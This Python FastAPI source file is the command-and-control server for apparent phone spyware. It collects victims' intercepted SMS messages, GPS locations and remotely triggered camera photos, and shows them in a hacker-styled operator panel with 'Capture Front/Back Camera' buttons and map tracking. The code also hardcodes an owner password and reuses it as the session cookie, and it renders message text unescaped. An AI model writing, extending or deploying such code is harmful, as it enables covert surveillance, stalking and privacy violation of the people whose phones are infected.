import sqlite3
import random
import string
from datetime import datetime
from fastapi import FastAPI, Request, Form, Response
from fastapi.responses import HTMLResponse, RedirectResponse, JSONResponse

app = FastAPI()
DB_PATH = "sms.db"

# ================= OWNER CREDENTIALS =================
OWNER_PASSWORD = "vanshx6942"

# ================= DATABASE SETUP =================
def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS devices (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT UNIQUE NOT NULL,
            device_name TEXT NOT NULL,
            sim_number TEXT,
            last_location TEXT,
            camera_command TEXT DEFAULT 'NONE',
            camera_photo TEXT DEFAULT 'NONE'
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS sms (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT NOT NULL,
            sender TEXT NOT NULL,
            message TEXT NOT NULL,
            timestamp TEXT NOT NULL
        )
    """)
    conn.commit()
    conn.close()

init_db()

def generate_device_key():
    return "DEV-" + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))

# ================= APIs FOR APK =================
@app.post("/api/register")
async def register_device(device_name: str = Form(...), sim_number: str = Form(default="Unknown")):
    key = generate_device_key()
    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT INTO devices (device_key, device_name, sim_number) VALUES (?, ?, ?)", (key, device_name, sim_number))
    conn.commit()
    conn.close()
    return {"status": "ok", "device_key": key}

@app.post("/api/location")
async def update_location(device_key: str = Form(...), latitude: str = Form(...), longitude: str = Form(...)):
    loc_str = f"{latitude},{longitude}"
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET last_location = ? WHERE device_key = ?", (loc_str, device_key))
    conn.commit()
    conn.close()
    return {"status": "ok"}

@app.get("/api/get_command/{device_key}")
async def get_command(device_key: str):
    conn = sqlite3.connect(DB_PATH)
    res = conn.execute("SELECT camera_command FROM devices WHERE device_key = ?", (device_key,)).fetchone()
    conn.close()
    if res and res[0] != 'NONE':
        # Command padhte hi usko reset kar do taaki baar baar capture na ho
        conn = sqlite3.connect(DB_PATH)
        conn.execute("UPDATE devices SET camera_command = 'NONE' WHERE device_key = ?", (device_key,))
        conn.commit()
        conn.close()
        return {"command": res[0]}
    return {"command": "NONE"}

@app.post("/api/upload_photo")
async def upload_photo(device_key: str = Form(...), photo_base64: str = Form(...)):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET camera_photo = ? WHERE device_key = ?", (photo_base64, device_key))
    conn.commit()
    conn.close()
    return {"status": "ok"}

@app.post("/api/sms")
async def receive_sms(device_key: str = Form(...), sender: str = Form(...), message: str = Form(...)):
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    conn = sqlite3.connect(DB_PATH)
    conn.execute("INSERT INTO sms (device_key, sender, message, timestamp) VALUES (?, ?, ?, ?)", (device_key, sender, message, now))
    conn.commit()
    conn.close()
    return {"status": "ok"}

# ================= OWNER PANEL =================
@app.get("/owner/login", response_class=HTMLResponse)
async def login_page():
    return HTMLResponse("""
    <body style='background:#000;color:#0f0;font-family:monospace;padding:50px;display:flex;justify-content:center;'>
    <div style='border:1px solid #0f0;padding:30px;box-shadow:0 0 15px #0f0;'>
        <h2>_ OWNER_LOGIN</h2>
        <form method='post'>
            <input type='password' name='password' placeholder='Password' required style='background:#000;border:1px solid #0f0;color:#0f0;padding:10px;margin-bottom:10px;width:100%;'>
            <button type='submit' style='background:#0f0;color:#000;padding:10px;width:100%;font-weight:bold;cursor:pointer;'>LOGIN</button>
        </form>
    </div>
    </body>
    """)

@app.post("/owner/login")
async def login_submit(response: Response, password: str = Form(...)):
    if password == OWNER_PASSWORD:
        resp = RedirectResponse("/owner", status_code=302)
        resp.set_cookie("owner_token", OWNER_PASSWORD, httponly=True, max_age=60*60*24*7)
        return resp
    return RedirectResponse("/owner/login", status_code=302)

@app.get("/owner/logout")
async def logout():
    resp = RedirectResponse("/owner/login", status_code=302)
    resp.delete_cookie("owner_token")
    return resp

@app.get("/owner", response_class=HTMLResponse)
async def owner_panel(request: Request):
    if request.cookies.get("owner_token") != OWNER_PASSWORD:
        return RedirectResponse("/owner/login", status_code=302)
    
    conn = sqlite3.connect(DB_PATH)
    devices = conn.execute("SELECT * FROM devices").fetchall()
    conn.close()
    
    html = "<body style='background:#000;color:#0f0;font-family:monospace;padding:20px;'>"
    html += "<h1>&gt;_ OWNER_PANEL</h1>"
    html += f"<h3 style='border:1px solid #0f0;display:inline-block;padding:10px;'>TOTAL_DEVICES: {len(devices)}</h3>"
    html += "<a href='/owner/logout' style='float:right;color:red;text-decoration:none;border:1px solid red;padding:5px 10px;'>LOGOUT</a><hr><br>"
    
    for d in devices:
        html += f"""
        <div style='border:1px solid #0f0;padding:15px;margin-bottom:15px;background:rgba(0,255,0,0.05);'>
            <h3>📱 {d[2]}</h3>
            <p>Device Key: <code style='color:yellow; font-size:16px;'>{d[1]}</code></p>
            <p>SIM Number: {d[3]}</p>
            <a href='/admin?key={d[1]}' style='color:cyan;font-weight:bold;'>[ Go to Admin Panel for this device ]</a>
        </div>
        """
    
    html += "</body>"
    return HTMLResponse(html)

# ================= ADMIN PANEL =================
@app.get("/admin", response_class=HTMLResponse)
async def admin_panel(key: str = None):
    if not key:
        return HTMLResponse("""
        <body style='background:#000;color:#0f0;font-family:monospace;padding:50px;display:flex;justify-content:center;'>
        <div style='border:1px solid #0f0;padding:30px;box-shadow:0 0 15px #0f0;'>
            <h2>_ ADMIN_ACCESS</h2>
            <form>
                <input name='key' placeholder='Enter Device Key' required style='background:#000;border:1px solid #0f0;color:#0f0;padding:10px;margin-bottom:10px;width:100%;'>
                <button type='submit' style='background:#0f0;color:#000;padding:10px;width:100%;font-weight:bold;cursor:pointer;'>ACCESS</button>
            </form>
        </div>
        </body>
        """)
    
    conn = sqlite3.connect(DB_PATH)
    device = conn.execute("SELECT * FROM devices WHERE device_key = ?", (key,)).fetchone()
    sms_list = conn.execute("SELECT * FROM sms WHERE device_key = ? ORDER BY id DESC", (key,)).fetchall()
    conn.close()
    
    if not device:
        return HTMLResponse("<body style='background:#000;color:red;font-family:monospace;padding:50px;'><h1>INVALID DEVICE KEY!</h1></body>")

    loc_link = "No Location Data" if not device[4] else f"<a href='https://maps.google.com/?q={device[4]}' target='_blank' style='color:cyan;font-size:18px;'>📍 Track on Google Maps</a>"
    cam_photo = "No Photo" if device[6] == 'NONE' else f"<img src='data:image/jpeg;base64,{device[6]}' width='300' style='border:2px solid #0f0;'><br><a href='data:image/jpeg;base64,{device[6]}' download='photo.jpg' style='color:yellow;'>Download Photo</a>"

    html = f"<body style='background:#000;color:#0f0;font-family:monospace;padding:20px;'>"
    html += f"<h1>ADMIN PANEL: {device[2]}</h1>"
    
    html += f"<div style='border:1px solid #0f0;padding:10px;margin-bottom:20px;'>"
    html += f"<h3>Live Location:</h3> {loc_link}</div>"
    
    html += f"<div style='border:1px solid #0f0;padding:10px;margin-bottom:20px;'>"
    html += f"<h3>Camera Access:</h3>"
    html += f"<form action='/admin/send_command' method='post'>"
    html += f"<input type='hidden' name='key' value='{key}'>"
    html += f"<button name='cmd' value='FRONT' style='background:#0f0;padding:10px;font-weight:bold;cursor:pointer;'>Capture Front Camera</button> "
    html += f"<button name='cmd' value='BACK' style='background:#0f0;padding:10px;font-weight:bold;cursor:pointer;'>Capture Back Camera</button>"
    html += f"</form>"
    html += f"<p><i>(Wait 10 seconds after clicking, then refresh page)</i></p>"
    html += f"<p>Latest Photo:<br>{cam_photo}</p></div>"
    
    html += "<h3>Live SMS Logs:</h3>"
    html += "<div style='border:1px solid #0f0; padding:10px; height:300px; overflow-y:scroll;'>"
    for s in sms_list:
        html += f"<div style='border-bottom:1px solid #333; padding:5px;'><b>From:</b> {s[2]} <br><b>Msg:</b> {s[3]} <br><span style='color:gray;'>[{s[4]}]</span></div><br>"
    html += "</div>"

    html += "<a href='/owner' style='color:cyan;'>Back to Owner Panel</a>"
    html += "</body>"
    return HTMLResponse(html)

@app.post("/admin/send_command")
async def send_command(key: str = Form(...), cmd: str = Form(...)):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("UPDATE devices SET camera_command = ? WHERE device_key = ?", (cmd, key))
    conn.commit()
    conn.close()
    return RedirectResponse(f"/admin?key={key}", status_code=302)
